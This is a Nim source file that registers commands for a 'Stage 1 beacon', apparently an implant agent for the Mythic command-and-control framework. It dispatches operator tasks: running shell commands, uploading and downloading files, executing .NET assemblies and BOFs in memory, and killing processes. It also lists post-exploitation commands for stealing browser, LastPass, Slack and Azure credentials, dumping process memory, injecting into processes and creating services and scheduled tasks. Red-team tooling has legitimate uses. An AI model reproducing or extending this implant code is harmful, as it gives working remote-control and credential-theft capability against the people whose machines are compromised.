## Command registry for the Stage 1 beacon.
## Replaces the 40-case inline dispatch in the original job.nim.
import asyncdispatch
import json
import strutils
import ../commands/cat
import ../commands/cd
import ../commands/cp
import ../commands/curl
import ../commands/drives
import ../commands/getav
import ../commands/getenv
import ../commands/kill
import ../commands/ls
import ../commands/mkdir
import ../commands/mv
import ../commands/ps
import ../commands/pwd
import ../commands/rm
import ../commands/setenv
import ../commands/shell
import ../commands/unsetenv
import config, task, chunking, debug

# NOTE: the socks, register_file and runPE modules don't exist in the repo,
# so those case branches are left out with a TODO below.
# TODO: socks / register_file / runpe commands — modules missing from repo

# Typed BOF wrappers (trustedsec/cs-situational-awareness-bof). Their Mythic
# definitions rewrite every task into the generic {file, entry, args} JSON
# that execute_bof consumes, so all of them dispatch to handleBof (FR-16).
# NOTE: these commands are shipped by the separate Nimbus Armory package.
# The dispatch tables below are inert unless the Armory wrapper modules are
# installed into mythic/agent_functions/; the core agent works without them.
const bofWrapperCommands* = [
  "aadjoininfo", "adcs_enum", "adcs_enum_com", "adcs_enum_com2",
  "adrblist", "adrbperms", "adrbstatus", "adv_audit_policies", "arp",
  "cacls", "dir", "driversigs", "enumLocalSessions", "enum_filter_driver",
  "env", "findLoadedModule", "get-netsession", "get-netsession2",
  "get_dpapi_system", "get_password_policy", "get_session_info", "hostname",
  "ipconfig", "ldapsearch", "ldapsecuritycheck", "list_firewall_rules",
  "listdns", "listmods", "listpipes", "locale", "md5", "netgroup",
  "netlocalgroup", "netlocalgroup2", "netloggedon", "netloggedon2",
  "netshares", "netstat", "nettime", "netuptime", "netuse", "netuser",
  "netuserenum", "netview", "nonpagedldapsearch", "notepad", "nslookup",
  "probe", "reg_query", "regsession", "resources", "routeprint", "sc_enum",
  "sc_qc", "sc_qdescription", "sc_qfailure", "sc_qtriggerinfo", "sc_query",
  "schtasksenum", "schtasksquery", "sha1", "sha256", "sha512", "tasklist",
  "uptime", "useridletime", "vol", "vssenum", "whoami", "windowlist",
  "winver", "wmi_query",
]

# Typed BOF wrappers (CS-Remote-OPs-BOF, C2-Tool-Collection, SQL-BOF,
# Kerbeus-BOF). Same dispatch contract as the SA wrappers above.
const bofWrapperCommandsM45* = [
  "1434udp", "adcs_request", "adcs_request_on_behalf",
  "adduser", "addusertogroup", "adsi", "agentcmd",
  "agentstatus", "ask_mfa", "checkrpc",
  "chromekey", "clipboardinject", "clr", "columns",
  "conhost", "createremotethread", "ctray",
  "databases", "dde", "disableuser",
  "enableuser",
  "get_azure_token", "get_priv", "ghost_task",
  "global_unprotect", "impersonate", "info",
  "kernelcallbacktable",
          "lastpass", "links", "make_token_cert", "ntcreatethread",
  "ntqueueapcthread", "office_tokens", "olecmd",
  "procdump", "processdestroy", "processlisthandles",
    "query", "reg_delete", "reg_save",
  "reg_set", "rows", "sc_config", "sc_create",
  "sc_delete", "sc_description", "sc_failure", "sc_start",
  "sc_stop", "schtaskscreate", "schtasksdelete", "schtasksrun",
  "schtasksstop", "search", "setthreadcontext", "setuserpass",
  "shspawnas", "shutdown", "slack_cookie", "slackkey",
  "smb", "sql_whoami",
  "stayawake", "suspendresume", "svcctrl",
  "tables", "togglemodule", "tooltip", "unexpireuser",
  "users", "uxsubclassinfo",
  "xpcmd",
]

proc parseTaskParams(t: Task): JsonNode =
  if '{' in t.parameters: parseJson(t.parameters) else: %*{}

proc execute*(task: Task, jtemp: Job, cfg: Config, runningJobs: seq[Job]): Future[string] {.async.} =
  let p = parseTaskParams(task)

  if task.action.toLower() in bofWrapperCommands or
     task.action.toLower() in bofWrapperCommandsM45:
    # Typed wrapper: Mythic already rewrote the args to {file, entry, args}
    result = await chunking.handleBof(jtemp, p, cfg)
    return

  case task.action.toLower()
  of "cat":
    result = await cat.execute(p["path"].getStr())
  of "cd":
    let spawnResult = await cd.execute(task.parameters)
    result = "Successfully changed working directory to " & task.parameters & "? : " & $(spawnResult)
  of "cp":
    result = $(await cp.execute(p["source"].getStr(), p["destination"].getStr()))
  of "curl":
    let headers = if p.hasKey("headers"): p["headers"].getStr() else: ""
    let body = if p.hasKey("body"): p["body"].getStr() else: ""
    result = await curl.execute(p["url"].getStr(), p["method"].getStr(), headers, body)
  of "download":
    result = await chunking.handleDownload(jtemp, p, cfg)
  of "drives":
    result = $(await drives.execute())
  of "execute_assembly":
    result = await chunking.handleAssembly(jtemp, p, cfg)
  of "execute_bof":
    result = await chunking.handleBof(jtemp, p, cfg)
  of "exit":
    debug "It's been a fun ride but all good things eventually come to an end..."
    quit(QuitSuccess)
  of "getav":
    result = await getav.execute()
  of "getenv":
    result = $(await getenv.execute())
  of "jobs":
    jtemp.Success = true
    for job in runningJobs:
      result &= $(job) & "\n"
  of "kill":
    result = $(await kill.execute(parseInt(task.parameters)))
  of "ls":
    result = $(await ls.execute(p["path"].getStr()))
  of "mkdir":
    result = $(await mkdir.execute(task.parameters))
  of "mv":
    result = $(await mv.execute(p["source"].getStr(), p["destination"].getStr()))
  of "ps":
    result = await ps.execute()
  of "pwd":
    result = await pwd.execute()
  of "rm":
    result = $(await rm.execute(p["path"].getStr()))
  of "setenv":
    let parts = task.parameters.split(" ")
    result = $(await setenv.execute(parts[0], parts[1]))
  of "shell":
    result = await shell.execute(task.parameters)
  of "sleep":
    # Update jitter/interval in-place on the config returned to the beacon loop
    cfg.Jitter = if p.hasKey("jitter"): p["jitter"].getInt() else: cfg.Jitter
    cfg.Sleep = if p.hasKey("interval"): p["interval"].getInt() else: cfg.Sleep
    debug "newJitter: ", cfg.Jitter
    debug "newInterval: ", cfg.Sleep
    result = ""
  of "unsetenv":
    result = $(await unsetenv.execute(task.parameters))
  of "upload":
    result = await chunking.handleUpload(jtemp, p, cfg)
  else:
    jtemp.Success = false
    jtemp.Completed = true
    result = "Command not implemented"
